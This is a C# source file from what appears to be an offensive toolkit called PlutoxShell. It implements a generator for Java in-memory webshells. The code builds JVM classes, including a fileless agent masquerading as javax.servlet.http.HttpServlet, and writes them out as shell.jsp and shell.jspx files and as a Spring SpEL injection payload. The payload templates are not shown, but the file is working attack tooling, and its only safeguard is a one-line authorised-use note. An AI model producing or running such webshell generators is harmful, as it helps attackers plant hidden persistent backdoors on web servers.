using System.Text;

namespace PlutoxShell.Builtin.Native.Features.Generators;

/// <summary>Java MSMAP 内存马生成器，所有源码与 CLASS 均在当前 .NET 进程内生成。</summary>
public sealed class MsmapFeature : INativeFeature
{
    private static readonly UTF8Encoding Utf8 = new(false);

    public string Id => "msmap";

    public async Task<NativeScanResult> ExecuteAsync(
        NativeScanRequest request,
        NativeExecutionContext context,
        CancellationToken cancellationToken)
    {
        var options = MsmapCatalog.Parse(request);
        cancellationToken.ThrowIfCancellationRequested();
        context.Progress(10, $"正在生成 {options.Container}/{options.Model} 源码");

        var outputRoot = ResolveOutputRoot(request.Output, context.OutputDirectory, options.Format);
        Directory.CreateDirectory(outputRoot);
        var result = new NativeScanResult();
        var source = MsmapTemplates.JavaSource(options);
        var sourcePath = SourcePath(outputRoot, request.Output, options);
        await WriteText(sourcePath, source, result, cancellationToken).ConfigureAwait(false);

        byte[]? classBytes = null;
        byte[]? agentBytes = null;
        var classBase64 = "";
        var agentBase64 = "";
        if (options.AutoBuild)
        {
            context.Progress(35, "正在以纯 C# 生成 JVM CLASS");
            classBytes = MsmapClassWriter.Build(options, source);
            classBase64 = Convert.ToBase64String(classBytes);
            var classPath = Path.Combine(outputRoot, RelativeClassPath(options));
            await WriteBytes(classPath, classBytes, result, cancellationToken).ConfigureAwait(false);

            if (options.Model == "javax")
            {
                context.Progress(50, "正在生成 AgentFileless 引导产物");
                var agentSource = MsmapTemplates.AgentSource(options.InternalClassName, classBytes);
                var agentSourcePath = Path.Combine(outputRoot, "AgentFileless.java");
                await WriteText(agentSourcePath, agentSource, result, cancellationToken).ConfigureAwait(false);
                agentBytes = MsmapClassWriter.Build(options, agentSource, "AgentFileless", agent: true, classBytes);
                agentBase64 = Convert.ToBase64String(agentBytes);
                await WriteBytes(Path.Combine(outputRoot, "AgentFileless.class"), agentBytes, result, cancellationToken)
                    .ConfigureAwait(false);
                await WriteText(Path.Combine(outputRoot, "AgentFileless.class.b64"), agentBase64, result, cancellationToken)
                    .ConfigureAwait(false);
            }

            if (options.Container == "spring" && options.Model == "handler")
            {
                await WriteText(Path.Combine(outputRoot, "SpringHandler.spel"), MsmapTemplates.SpringSpel(classBase64),
                    result, cancellationToken).ConfigureAwait(false);
            }
        }

        cancellationToken.ThrowIfCancellationRequested();
        context.Progress(70, "正在写入请求的封装格式");
        if (options.Format is "base64" or "all")
        {
            await WriteText(Path.Combine(outputRoot, RelativeClassPath(options) + ".b64"), classBase64,
                result, cancellationToken).ConfigureAwait(false);
        }

        if (options.Format is "jsp" or "all" && !(options.Container == "spring" && options.Model == "handler"))
        {
            var payload = agentBase64.Length > 0 ? agentBase64 : classBase64;
            await WriteText(Path.Combine(outputRoot, "shell.jsp"), MsmapTemplates.Jsp(payload, xml: false),
                result, cancellationToken).ConfigureAwait(false);
        }

        if (options.Format is "jspx" or "all" && !(options.Container == "spring" && options.Model == "handler"))
        {
            var payload = agentBase64.Length > 0 ? agentBase64 : classBase64;
            await WriteText(Path.Combine(outputRoot, "shell.jspx"), MsmapTemplates.Jsp(payload, xml: true),
                result, cancellationToken).ConfigureAwait(false);
        }

        cancellationToken.ThrowIfCancellationRequested();
        result.Summary = $"MSMAP {options.Container}/{options.Model}/{options.Decoder}/{options.Stub} 已生成 {result.Files.Count} 个文件";
        result.Records.Add(new NativeScanRecord
        {
            Title = "生成组合",
            Value = options.Combination,
            Status = "success",
            Detail = $"format={options.Format}，auto-build={options.AutoBuild.ToString().ToLowerInvariant()}，输出目录={outputRoot}",
            Data =
            {
                ["language"] = options.Language,
                ["container"] = options.Container,
                ["model"] = options.Model,
                ["decoder"] = options.Decoder,
                ["stub"] = options.Stub,
                ["format"] = options.Format,
                ["auto-build"] = options.AutoBuild.ToString().ToLowerInvariant(),
                ["class"] = options.InternalClassName,
            },
        });
        result.Records.Add(new NativeScanRecord
        {
            Title = "输出文件",
            Value = string.Join(Environment.NewLine, result.Files),
            Status = "info",
            Detail = "Base64 文件解码后即为对应 CLASS 原始字节；仅限已获得合法授权的系统使用",
        });
        context.Progress(100, "MSMAP 生成完成");
        context.Log($"MSMAP 已生成 {result.Files.Count} 个文件：{outputRoot}", "success");
        return result;
    }

    private static string ResolveOutputRoot(string requested, string fallback, string format)
    {
        if (string.IsNullOrWhiteSpace(requested))
            return Path.GetFullPath(Path.Combine(fallback, $"msmap_{DateTime.Now:yyyyMMdd_HHmmss_fff}"));
        var full = Path.GetFullPath(requested);
        if ((format is "java" or "source") && full.EndsWith(".java", StringComparison.OrdinalIgnoreCase))
            return Path.GetDirectoryName(full) ?? fallback;
        return full;
    }

    private static string SourcePath(string outputRoot, string requested, MsmapOptions options)
    {
        if ((options.Format is "java" or "source") && requested.EndsWith(".java", StringComparison.OrdinalIgnoreCase))
            return Path.GetFullPath(requested);
        return Path.Combine(outputRoot, RelativeSourcePath(options));
    }

    private static string RelativeSourcePath(MsmapOptions options) => options.Model == "javax"
        ? Path.Combine("javax", "servlet", "http", "HttpServlet.java")
        : options.ClassName + ".java";

    private static string RelativeClassPath(MsmapOptions options) => options.Model == "javax"
        ? Path.Combine("javax", "servlet", "http", "HttpServlet.class")
        : options.ClassName + ".class";

    private static async Task WriteText(string path, string content, NativeScanResult result, CancellationToken cancellationToken)
    {
        Directory.CreateDirectory(Path.GetDirectoryName(path) ?? throw new InvalidOperationException("输出路径无效"));
        await File.WriteAllTextAsync(path, content, Utf8, cancellationToken).ConfigureAwait(false);
        result.Files.Add(path);
    }

    private static async Task WriteBytes(string path, byte[] content, NativeScanResult result, CancellationToken cancellationToken)
    {
        Directory.CreateDirectory(Path.GetDirectoryName(path) ?? throw new InvalidOperationException("输出路径无效"));
        await File.WriteAllBytesAsync(path, content, cancellationToken).ConfigureAwait(false);
        result.Files.Add(path);
    }
}
